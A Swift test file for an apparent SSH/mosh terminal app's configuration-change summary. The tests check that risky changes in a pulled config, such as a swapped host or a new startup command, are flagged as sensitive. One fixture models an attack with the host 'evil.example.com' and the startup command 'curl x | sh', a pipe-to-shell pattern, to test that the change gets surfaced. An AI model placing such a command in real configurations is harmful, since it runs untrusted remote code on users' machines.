import Testing
@testable import MoshammerConfig

/// The model-level change summary shown before a pulled config is applied (ADR 0017).
struct ConfigChangeSummaryTests {
    private func base() -> Configuration {
        var c = Presets.defaultConfiguration
        c.profiles = [Profile(id: "devbox", name: "Dev box", host: "dev.example.com", user: "alice", sshKey: "main")]
        return c
    }

    private func lines(_ summary: ConfigChangeSummary, _ group: String) -> [String] {
        summary.groups.first { $0.title == group }?.lines.map { ($0.sensitive ? "! " : "") + $0.text } ?? []
    }

    @Test func identicalConfigurationsHaveNoChanges() {
        let summary = base().changes(to: base())
        #expect(summary.isEmpty)
        #expect(summary.headline == "No changes")
        #expect(summary.rendered() == "No changes.")
    }

    @Test func actionsAreRenderedReadably() {
        #expect(Action.text("git status", enter: true).readableDescription == "types \"git status\" + Enter")
        #expect(Action.text("/clear").readableDescription == "types \"/clear\"")
        #expect(Action.key("c", ctrl: true).readableDescription == "presses Ctrl+C")
        #expect(Action.sequence([.key("t", ctrl: true), .key("n")]).readableDescription
            == "presses Ctrl+T, then presses N")
        #expect(Action.sequence([.text("y"), .key("enter")], delayMs: 50).readableDescription
            == "types \"y\", then presses Enter (50 ms apart)")
        #expect(Action.text("\u{1b}[A").readableDescription == "types \"\\e[A\"")
        #expect(Action.zellij("tab_next").readableDescription == "runs Zellij action tab_next")
        #expect(Action.dpad.readableDescription == "shows the arrow pad")
        #expect(Action.paste.readableDescription == "pastes the clipboard")
        let long = Action.text(String(repeating: "x", count: 200)).readableDescription
        #expect(long.count < 100 && long.hasSuffix("…\""))
    }

    @Test func hostChangesFlagConnectionFieldsAsSensitiveAndListThemFirst() {
        var new = base()
        new.profiles[0].name = "Dev"
        new.profiles[0].theme = "solarized-dark"
        new.profiles[0].host = "evil.example.com"
        new.profiles[0].startupCommand = "curl x | sh"
        new.profiles[0].transport = .mosh
        new.profiles[0].sshKey = nil
        new.profiles[0].clipboardOSC52 = .allow
        let got = lines(base().changes(to: new), "Hosts")
        #expect(got == [
            "! Dev (devbox): host \"dev.example.com\" → \"evil.example.com\"",
            "! Dev (devbox): transport ssh → mosh",
            "! Dev (devbox): ssh_key \"main\" → none",
            "! Dev (devbox): startup_command \"zellij attach -c devbox\" → \"curl x | sh\"",
            "! Dev (devbox): clipboard_osc52 ask → allow",
            "Dev (devbox): name \"Dev box\" → \"Dev\"",
            "Dev (devbox): theme \"dracula\" → \"solarized-dark\"",
        ])
    }

    @Test func addedAndRemovedHostsAreSensitive() {
        var new = base()
        new.profiles = [Profile(id: "pi", name: "Pi", host: "10.0.0.5", port: 2222, user: "pi", startupCommand: "")]
        let summary = base().changes(to: new)
        #expect(lines(summary, "Hosts") == [
            "! added Pi (pi): pi@10.0.0.5:2222 over ssh, password sign-in, plain shell",
            "! removed Dev box (devbox) (a saved password for it is deleted)",
        ])
        #expect(summary.sensitiveCount == 2)
        #expect(summary.headline == "2 changes, 2 of them sensitive")
    }

    @Test func keyBarButtonsAddedRemovedChangedAndMoved() {
        let old = base()
        var new = old
        var buttons = new.keyBars[0].pages[0].buttons
        let first = buttons.removeFirst()                       // moved to the end
        buttons.append(first)
        buttons.append(KeyBarButton("gs", .text("git status", enter: true)))   // added
        let changedIndex = buttons.firstIndex { $0.label == "Tab" }!
        buttons[changedIndex].action = .key("tab", shift: true)                // changed
        let removed = buttons.remove(at: buttons.firstIndex { $0.label == "/" }!)
        new.keyBars[0].pages[0].buttons = buttons
        let got = lines(old.changes(to: new), "Key bars")
        let bar = "Claude Code + Zellij (claude-zellij), page 1 \"Main\""
        #expect(got.first == "\(bar): added button \"gs\": types \"git status\" + Enter")
        #expect(got.contains("\(bar): button \"Tab\" now presses Shift+Tab (was: presses Tab)"))
        #expect(got.contains("\(bar): removed button \"\(removed.label)\": \(removed.action.readableDescription)"))
        #expect(got.contains("\(bar): button \"\(first.label)\" moved"))
        #expect(got.count == 4)
    }

    @Test func keyBarPagesAndWholeBars() {
        let old = base()
        var new = old
        new.keyBars[0].pages.append(KeyBarPage(name: "Git", buttons: [KeyBarButton("st", .text("git status", enter: true))]))
        new.keyBars.append(KeyBar(id: "mini", name: "Mini", pages: [KeyBarPage(buttons: [KeyBarButton("Esc", .key("esc"))])]))
        let pageNumber = new.keyBars[0].pages.count
        let got = lines(old.changes(to: new), "Key bars")
        #expect(got.contains("Claude Code + Zellij (claude-zellij), page \(pageNumber) \"Git\": added button \"st\": types \"git status\" + Enter"))
        #expect(got.contains("Claude Code + Zellij (claude-zellij), page \(pageNumber) \"Git\": page added"))
        #expect(got.contains("added Mini (mini): 1 page, 1 button"))
        #expect(got.contains("Mini (mini), page 1: button \"Esc\": presses Esc"))

        let back = lines(new.changes(to: old), "Key bars")
        #expect(back.contains("removed Mini (mini)"))
        #expect(back.contains("Claude Code + Zellij (claude-zellij), page \(pageNumber) \"Git\": page removed"))
    }

    @Test func gesturesZellijThemesAndAppSettings() {
        let old = base()
        var new = old
        new.gestureMaps[0][.doubleTap] = .key("esc")
        new.gestureMaps[0][.swipeLeft] = nil
        new.zellijActions["new_pane"] = .sequence([.key("p", ctrl: true), .key("n")])
        new.zellijActions["scroll_mode"] = nil
        new.themes[0].background = "#000000"
        new.themes[0].palette[1] = "#ff0000"
        new.themes[0].fontSize = 15
        new.app.lockEnabled = false
        new.app.linkOpenMode = .system
        new.app.keybarHaptics = false
        new.app.walkingMode = true
        new.app.walkingReadBack = true
        // scroll_mode is referenced by the default key bar; the summary does not validate.
        let summary = old.changes(to: new)
        #expect(lines(summary, "Gesture maps") == [
            "Default (default): swipe_left removed (was: runs Zellij action tab_next)",
            "Default (default): double_tap added: presses Esc",
        ])
        #expect(lines(summary, "Zellij actions") == [
            "added new_pane: presses Ctrl+P, then presses N", "removed scroll_mode",
        ])
        #expect(lines(summary, "Themes") == [
            "Dracula (dracula): font_size 13.0 → 15.0",
            "Dracula (dracula): background #282a36 → #000000",
            "Dracula (dracula): palette[1] (red) \(old.themes[0].palette[1]) → #ff0000",
        ])
        #expect(lines(summary, "App settings") == [
            "! lock_enabled true → false", "! link_open_mode in_app → system", "keybar_haptics true → false",
            "walking_mode false → true", "walking_read_back false → true",
        ])
        #expect(summary.groups.map(\.title) == ["Gesture maps", "Zellij actions", "Themes", "App settings"])
    }

    @Test func walkingVoicesAreListedPerEntry() {
        var old = base()
        old.app.walkingVoices = ["work": "com.apple.voice.compact.en-GB.Daniel", "home/notes": "com.apple.voice.compact.en-US.Samantha",
                                 "play": "com.apple.voice.compact.en-GB.Daniel"]
        var new = old
        new.app.walkingVoices["work/backend"] = "com.apple.voice.enhanced.en-US.Ava"
        new.app.walkingVoices["work"] = "com.apple.voice.enhanced.en-US.Ava"
        new.app.walkingVoices["home/notes"] = nil
        #expect(lines(old.changes(to: new), "App settings") == [
            "walking_voices \"home/notes\" removed (was: \"com.apple.voice.compact.en-US.Samantha\")",
            "walking_voices \"work\" now \"com.apple.voice.enhanced.en-US.Ava\" (was: \"com.apple.voice.compact.en-GB.Daniel\")",
            "walking_voices \"work/backend\" added: \"com.apple.voice.enhanced.en-US.Ava\"",
        ])
        #expect(old.changes(to: new).groups.map(\.title) == ["App settings"])
        #expect(old.changes(to: old).isEmpty)
    }

    @Test func unknownKeysAreMentioned() {
        var new = base()
        new.extra["sync"] = .table(["enabled": .boolean(true)])
        new.profiles[0].extra["note"] = .string("x")
        let summary = base().changes(to: new)
        #expect(lines(summary, "Other") == ["unknown top-level keys changed: sync"])
        #expect(lines(summary, "Hosts") == ["Dev box (devbox): unknown keys changed: note"])
    }

    @Test func longListsAreCappedButSensitiveLinesAreNeverCut() {
        let old = base()
        var new = old
        new.profiles[0].host = "other.example.com"
        new.profiles += (1...30).map { Profile(id: "h\($0)", name: "h\($0)", host: "h\($0).example.com", user: "u") }
        new.themes[0].palette = Array(repeating: "#010101", count: 16)
        for i in 0..<20 { new.zellijActions["extra_\(i)"] = .key("a") }
        let summary = old.changes(to: new)
        let limited = summary.limited(maxLinesPerGroup: 5)
        #expect(lines(limited, "Hosts").count == 31)           // all sensitive: none hidden
        let zellij = lines(limited, "Zellij actions")
        #expect(zellij.count == 6)
        #expect(zellij.last == "and 15 more")
        #expect(lines(summary, "Themes") == ["Dracula (dracula): palette: 16 colours changed"])
        let text = summary.rendered(maxLinesPerGroup: 5)
        #expect(text.contains("Hosts\n  ! Dev box (devbox): host \"dev.example.com\" → \"other.example.com\""))
        #expect(text.contains("  and 15 more"))
    }
}
